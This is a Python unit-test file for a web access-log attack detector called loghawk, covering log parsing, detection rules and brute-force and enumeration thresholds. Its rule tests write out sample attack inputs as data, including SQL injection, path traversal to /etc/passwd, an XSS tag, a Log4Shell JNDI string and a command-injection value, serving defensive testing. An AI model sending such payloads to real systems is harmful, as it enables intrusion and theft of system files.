import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import loghawk


class ParseTests(unittest.TestCase):
    def test_parse_combined(self):
        line = ('203.0.113.7 - - [23/Dec/2026:02:06:21 +0200] "GET /a?q=1 HTTP/1.1" '
                '200 512 "-" "curl/8.5.0"')
        ev = loghawk.parse_combined(line)
        self.assertEqual(ev["ip"], "203.0.113.7")
        self.assertEqual(ev["method"], "GET")
        self.assertEqual(ev["target"], "/a?q=1")
        self.assertEqual(ev["status"], 200)
        self.assertEqual(ev["ua"], "curl/8.5.0")

    def test_common_format_without_referer(self):
        line = '198.51.100.24 - - [23/Dec/2026:02:00:37 +0200] "GET / HTTP/1.1" 200 512'
        ev = loghawk.parse_combined(line)
        self.assertEqual(ev["ip"], "198.51.100.24")
        self.assertEqual(ev["ua"], "")

    def test_garbage_is_rejected(self):
        self.assertIsNone(loghawk.parse_combined("this is not a log line"))

    def test_json_line(self):
        ev = loghawk.parse_json_line(
            '{"remote_ip": "203.0.113.9", "method": "POST", "uri": "/login", "status": 401}')
        self.assertEqual(ev["ip"], "203.0.113.9")
        self.assertEqual(ev["status"], 401)


class RuleTests(unittest.TestCase):
    def rules_for(self, target, ua="Mozilla/5.0"):
        ev = {"target": target, "ua": ua, "method": "GET", "status": 200}
        return [hit[0] for hit in loghawk.inspect(ev)]

    def test_sqli(self):
        self.assertIn("sqli", self.rules_for("/s?q=1' OR '1'='1"))

    def test_traversal(self):
        self.assertIn("traversal", self.rules_for("/../../../../etc/passwd"))

    def test_xss(self):
        self.assertIn("xss", self.rules_for("/s?q=%3Cscript%3Ealert(1)%3C/script%3E"))

    def test_log4shell(self):
        self.assertIn("log4shell", self.rules_for("/l?n=${jndi:ldap://x/a}"))

    def test_command_injection(self):
        self.assertIn("cmdi", self.rules_for("/e?f=a.pdf;cat /etc/passwd"))

    def test_sensitive_path(self):
        self.assertIn("sensitive-path", self.rules_for("/.env"))

    def test_scanner_user_agent(self):
        self.assertIn("scanner", self.rules_for("/", ua="sqlmap/1.8.2#stable"))

    def test_clean_request_matches_nothing(self):
        self.assertEqual(self.rules_for("/ar/services?category=plumbing"), [])


class AnalyzeTests(unittest.TestCase):
    def run_log(self, lines):
        with tempfile.NamedTemporaryFile("w", suffix=".log", delete=False) as fh:
            fh.write("\n".join(lines) + "\n")
            path = fh.name
        try:
            return loghawk.analyze([path])
        finally:
            os.unlink(path)

    def test_brute_force_threshold(self):
        lines = [f'198.51.100.77 - - [23/Dec/2026:02:00:{i:02d} +0200] '
                 f'"POST /login HTTP/1.1" 401 340 "-" "Mozilla/5.0"' for i in range(10)]
        result = self.run_log(lines)
        self.assertIn("brute-force", result["summary"]["by_rule"])

    def test_enumeration_threshold(self):
        lines = [f'198.51.100.99 - - [23/Dec/2026:02:00:{i:02d} +0200] '
                 f'"GET /p{i} HTTP/1.1" 404 140 "-" "gobuster/3.6"' for i in range(26)]
        result = self.run_log(lines)
        self.assertIn("enumeration", result["summary"]["by_rule"])

    def test_quiet_log_reports_nothing(self):
        lines = ['198.51.100.24 - - [23/Dec/2026:02:00:37 +0200] "GET / HTTP/1.1" '
                 '200 512 "-" "Mozilla/5.0"']
        result = self.run_log(lines)
        self.assertEqual(result["summary"]["attack_events"], 0)
        self.assertEqual(result["sources"], [])


if __name__ == "__main__":
    unittest.main()
